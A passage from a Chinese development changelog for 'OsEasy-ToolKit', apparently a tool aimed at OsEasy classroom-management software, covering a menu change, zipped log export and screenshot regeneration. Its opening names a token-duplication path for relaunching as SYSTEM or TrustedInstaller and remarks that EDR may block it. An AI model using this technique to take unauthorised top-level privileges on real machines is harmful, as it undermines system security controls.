  `DuplicateTokenEx` → `SetTokenInformation` → `CreateProcessAsUser` 全是代码路径，
  没有执行证据。
- **TI 服务的启动时序**：`sc start` 返回成功不代表 PID 立刻可见，代码里轮询 12 次 × 0.5 s；
  真机上 CBS 忙的时候可能更慢。
- **`winsta0\default` 的 ACL**：TI 令牌里有没有能让窗口站接受的组（按「含 Administrators」
  推断的），没验证。窗口不出来时先用 probe 路线确认令牌，再考虑给窗口站加 ACE —— 那一步要在会话 1
  里做，阶段 2 在会话 0 够不到，**没有实现**。
- **`SetTokenInformation` 对 TI 令牌**：TI 令牌的 Mandatory Label 比 SYSTEM 还高，改会话号
  是否被额外校验，未测。
- **杀软/EDR**：复制 TI 令牌是典型的高危动作，`DuplicateTokenEx` 那一跳被拦的可能性不小，
  报错只会给错误码，不会说明「已被拦截」。
- **probe 的输出编码**：`whoami /all` 走重定向时按控制台代码页写盘，中文系统常是 936；代码里
  按 utf-8 → mbcs → utf-16 逐个试，真实机器的落盘编码没验。
- **提权后的窗口与旧窗口并存**：和 1.28.8 一样，旧窗口不会自动关。

## 84. 提权入口收进「文件 → 尝试提权」二级菜单（1.28.10）

以前是文件菜单里平铺两条（以 SYSTEM 重启 / 以 TrustedInstaller 重启）：占位置，又容易点错。
现在收成一级一条、二级两种权限：

```text
文件
 ├ 保存全部日志                      Ctrl+S
 ├ 打开日志目录
 ├ 尝试提权 ▸
 │            ├ 以 SYSTEM 重启              NT AUTHORITY\SYSTEM
 │            └ 以 TrustedInstaller 重启    NT SERVICE\TrustedInstaller
 ├ ────────────────────
 └ 退出                              Ctrl+Q
```

要点：

- 一级菜单只有「尝试提权」一条；菜单名与条目都写成常量（`ELEV_MENU_LABEL`、`ELEV_ITEMS`），
  顺序就是权限从低到高，测试直接读这两个常量，不再靠散落的字符串对齐；
- 两条命令仍走同一个 `restart_as(app, target)`：检查前提（已是目标身份 / 不是管理员）→ 弹确认框
  列出两阶段完整计划 → 后台 `--elevate-system [--as ti]`；
- 二级菜单两条都是普通 command，没有 tearoff 虚线项，也不插分隔线（只有两项，插线反而更乱）；
- 快捷键不变（Ctrl+S / Ctrl+Q / F5）。提权**故意不给快捷键**：它会开一个新窗口，误触的代价太大。

### 测试

- GUI 场景直接读菜单结构：文件菜单第 3 项类型必须是 `cascade`、标签等于
  `ELEV_MENU_LABEL`，展开后恰好两条 command、顺序与 `ELEV_ITEMS` 一致；
- `test_local_trusted_elevation` 里再钉一遍常量与 `elevate.TARGET_SYSTEM` /
  `TARGET_TI` 的对应关系（菜单里的身份串必须是 elevate 认得的）。

### 未在本环境验证的部分

- 二级菜单在 Windows 上是**系统原生绘制**（Tk 的 tkMenu 走 uxtheme），本环境截图（X11 + clam）
  只能证明层级与文案，子菜单箭头、悬停高亮的实际观感没在 Windows 上看过。
- 无人登录/已提权的分支只在代码里，仍未真机执行 —— 与 1.28.8 / 1.28.9 的未验项相同。

## 85. Ctrl+S 改成「保存全部日志」：一次打成 zip（1.28.11）

以前 `Ctrl+S` 只存「当前这一页」的日志。排障时往往要连着看好几页（9030 命令回包、ARP 计划、
补丁树、抓包统计），得逐页点、逐页起名、逐页找。现在一次打成一个 zip，zip 里一页一个 `.log`，
另附一份 `index.txt`。

### 1. zip 长什么样

```text
OsEasyToolKit-logs-20261206-121530.zip
├ 01_9030_命令_Agent.log
├ 02_ARP_二层.log
├ 05_补丁.log
└ index.txt
```

index.txt 一页一行，**空页面也列出来**：

```text
OsEasy-ToolKit 全部页日志
生成时间: 2026-12-06 12:15:30
版本    : 1.28.11
页面数  : 12（有内容 3，空 9）

序号 | 页面 | 大小 | 行数 | zip 内文件
---- | ---- | ---- | ---- | ------------
01 | 9030 命令/Agent | 3.2 KB | 120 行 | 01_9030_命令_Agent.log
02 | 抓包 | 0 B | 0 行 | -（空，未写入）
...
日志仅存本机，不上传。
```

### 2. 几个刻意的取舍

| 决定 | 为什么 |
| --- | --- |
| 序号按**界面顺序**，而文件名里的序号只在真正写入时递增 | 序号是「界面第几页」，跳号就说明这页是空的，比重新编一遍更好定位 |
| 空页面不写文件，但**一定**出现在 index.txt 里 | 「本来就没日志」和「漏收了」在排障时是两件事 |
| 文件名形如 `01_页面标题.log`，标题里的 `/ \ : * ? " < > |` 全换掉 | 这些字符进不了 Windows 文件名，而 `9030 命令/Agent` 就是现成的例子 |
| zip 名 `OsEasyToolKit-logs-<时间戳>.zip`（ASCII 前缀） | 旧解压工具对中文名不一定友好；前缀固定，一堆日志包里也好认 |
| 正文 UTF-8 且末尾补换行 | 追加/合并日志时不会两条挤在一行 |
| 某一页的 `dump()` 抛异常只让那页变空 | 打包是排障动作，不能因为一页坏了整包失败 |

### 3. 代码位置（为什么拆两半）

| 文件 | 层 | 内容 |
| --- | --- | --- |
| `reporting/logbundle.py`（新） | 2 | 纯逻辑：`safe_title` / `entry_name` / `plan` / `stats` / `index_text` / `build_zip` / `bundle_name` |
| `app/gui/shell/logs.py`（新） | 4 | 界面那半：`panel_of`（四种挂法探测）/ `collect`（按 TAB_SPECS 收）/ `describe` / `save_all_logs`（文件框 + 状态栏） |
| `app/gui/shell/menu.py` | 4 | 菜单项改「保存全部日志」、`Ctrl+S` 指向它；旧的 `save_current_log` / `_log_of` 删除（274 → 212 行） |
| `app/gui/shell/statusbar.py` | 4 | 新增 `set_status(app, text)`：菜单与日志打包共用，不再各写一份 try/except |
| `config/ui.py` | 0 | 快捷键一览的文案跟着改（帮助菜单直接读这张表） |

纯逻辑放第 2 层的原因：Linux 上也能直接单测，不用起 Tk；界面那半只负责「把正文收上来 + 弹框」。

### 4. 测试

- `test_log_bundle_zip`：命名规则（非法字符、空白、空标题、超长截断）、序号 = 界面顺序、
  `stats` 四个计数、index.txt 里的空页标记、zip 内容 UTF-8 往返、全空时只写 index.txt；
- `test_log_panel_probe`：`log` / `panel` / `pane` / `pane.log` /
  `agent_panel.log` 五种挂法都认，优先级是「直挂优先于包一层」，坏面板只让那页变空，
  并断言 `menu.save_all_logs is logs.save_all_logs`（别为改名各自包一层）；
- GUI：文件菜单首项文案改成「保存全部日志」，并把文件对话框换掉后**真写一个 zip、真解回来核对**
  （含 index.txt 的空页标记与状态栏提示）。

### 5. 未在本环境验证的部分

- Windows 上 Tk 的保存对话框（`asksaveasfilename` + `filetypes`）长什么样、默认目录是否
  真落在 `logs/`：本环境只在 xvfb 下跑了非交互路径，对话框被测试替换掉了。
- 中文文件名在资源管理器 / 7-Zip / 记事本双击打开的表现：zip 内是 UTF-8 名字（Python 会置 UTF-8
  标志位），Win10 之后的资源管理器认；更老的工具可能显示成乱码。
- 各页 `dump()` 的真实体积：日志面板有行数上限（`config/limits.py`），大日志打 zip 的
  耗时与体积没实测。

## 86. 截图按页重拍：改哪页只拍哪页（1.28.12）

以前 `docs/.shots.json` 里只有一个整包指纹（界面源码 + config + 截图脚本），改任意一页
23 张全判过期、全量重拍约四分钟 —— 而多数改动只影响其中一两张。现在改成**按截图脚本分组**。

### 1. 谁对什么负责

每个截图脚本只对三样东西负责：**它自己** + **公共部分**（界面壳层 + `config/`）+
**它负责的页面目录**。

| 改了这里 | 谁过期 |
| --- | --- |
| `pages/patch/**` | 只有补丁那 5 张（`shot_memory` / `shot_patch` / `shot_patch_backup` / `shot_patch_fakescreen` / `shot_broadcast`） |
| `pages/arp/**` | 只有 ARP 那 2 张 |
| `shell/`（菜单、状态栏、页签装配） | 全部 23 张 —— 每张图里都有菜单与状态栏 |
| `config/ui.py`、`tooltips.py`、`app_info.py` 的**文案** | 全部 23 张（标题/配色/悬停文字到处都在） |
| `domain/commands/**` | 只有渲染命令表的 `shot_pages.py`（9030 / 8045 / 教师） |
| `config/version_info.py`（版本号） | **一张都不**（见下） |
| 别的截图脚本（如 `shot_agent.py` 之于补丁组） | 不影响 |

没被任何脚本认领的页面文件按「公共」处理（改了全过期）—— 宁可多拍几张，也不让改动
悄悄逃过门禁；新增页面时 `unclaimed_pages()` 会报出来，要求将其配置进
`GROUP_PAGES` 或显式列进 `PAGE_PUBLIC`。

实测（就是这一版做过的验证）：给 `pages/patch/tab.py` 追加一行注释，

```text
stale groups : ['shot_memory.py', 'shot_patch.py', 'shot_patch_backup.py',
                'shot_patch_fakescreen.py', 'shot_broadcast.py']
stale images : ['screenshot-patch-memory.png', 'screenshot-patch.png',
                'screenshot-patch-backup.png', 'screenshot-patch-fakescreen.png',
                'screenshot-patch-broadcast.png']
```

其余 18 张不动。

### 2. 版本号为什么单独拆出去

改版本号是每次发版都要做的事，而它**在任何一张截图里都看不见**：无窗口管理器的 xvfb 不画
标题栏，「关于」框也不在截图清单里。可它原先住在 `config/app_info.py`（公共部分），
一改就 23 张全过期。所以把版本三件套挪进 `config/version_info.py`，并把它写进
`scripts/shots.py` 的 `EXCLUDE_FILES`：

```python
EXCLUDE_FILES = ("oseasy_toolkit/config/version_info.py",)
```

`app_info.py` 里剩下的文案（`APP_NAME` / `USAGE_NOTICE` / `DISCLAIMER` /
标题模板）仍然参与指纹 —— 它们是真的会显示在状态栏和关于框里的。

### 3. 命令怎么用

| 命令 | 作用 |
| --- | --- |
| `python3 scripts/shots.py` | **只重拍过期的**（日常就用这一条） |
| `python3 scripts/shots.py --all` | 全部重拍（换主题、大改壳层、或怀疑图不对时） |
| `python3 scripts/shots.py --check` | 只检查，并列出过期的是哪几张、来自哪个脚本 |
| `python3 scripts/shots.py -k patch` | 名字匹配的那几张（调试用） |
| `python3 scripts/shots.py --adopt` | 不重拍，把当前截图认作最新（清单迁移 / 手工修图后） |

`--check` 的报错会写清「跑 python3 scripts/shots.py 只重拍这些」，不再让人去猜。

### 4. 这一版怎么验收的

- 新增 `test_shots_grouping`：分组表与 `SHOTS` 一一对应、每张图都有归属、
  `unclaimed_pages()` 为空、责任范围算得对（补丁页不影响 ARP 组、壳层影响所有人、
  命令表只算给 `shot_pages`、别人的脚本不算）、版本文件确实不在指纹里、
  不同组指纹互不相同、当前清单必须新鲜；
- `test_screenshots_fresh`（原有用例）改成模拟「某个分组指纹变样」，仍要求 `check()` 报错；
- `test_config_package` 追加了新配置模块的登记要求（`config.__all__` 必须包含
  `version_info`，否则「新加的配置没人知道」）；
- 真实抽查：改 `config/` 后只重拍 teacher 那张，`md5sum` 与旧图**完全一致**
  （证明版本号迁移没动像素），其余用 `--adopt` 认下，省掉一次四分钟的全量重拍。

### 5. 仍然要注意的

- 「公共部分」故意做得保守：`shell/` 和 `config/` 里任何一行改动都会让 23 张全过期。
  这是正确的 —— 菜单文字、状态栏、配色确实出现在每一张图里。
- `--adopt` 表示「认定当前截图即为正确」。它不校验像素，别拿它糊过真实改动；
  拿不准就 `--all`。
- 验证环境只有 xvfb + clam 主题，Windows 上的原生观感差异仍然只能在真机上确认（与 §76 的未验项相同）。

## 87. 文档口径统一：面向公开仓库的叙述方式（1.28.13）

仓库转为公开后，本文档的叙述从「逐条回答单一使用者的开发记录」调整为「面向任意读者的技术说明」；
技术结论、命令与截图均未改动，只调整表述口径。

| 项 | 调整 |
| --- | --- |
| 首段定位 | 不再引用内部工作目录与脚本数量，改为描述项目自身构成与运行方式 |
| 需求出处 | 原内联引用一律改写为中性表述（「需求」「问题」），不含对话式文本 |
| 人称 | 去除第二人称与第一人称，统一为「本项目 / 使用者 / 目标机」 |
| 验证范围 | 逐版的「未验证项」标题统一为「未在本环境验证的部分」，并在文首给出术语约定 |
| 内部路径 | 文档中的本机绝对路径与内部工作目录改为占位或相对路径 |

本节之后的版本继续按同一口径书写。
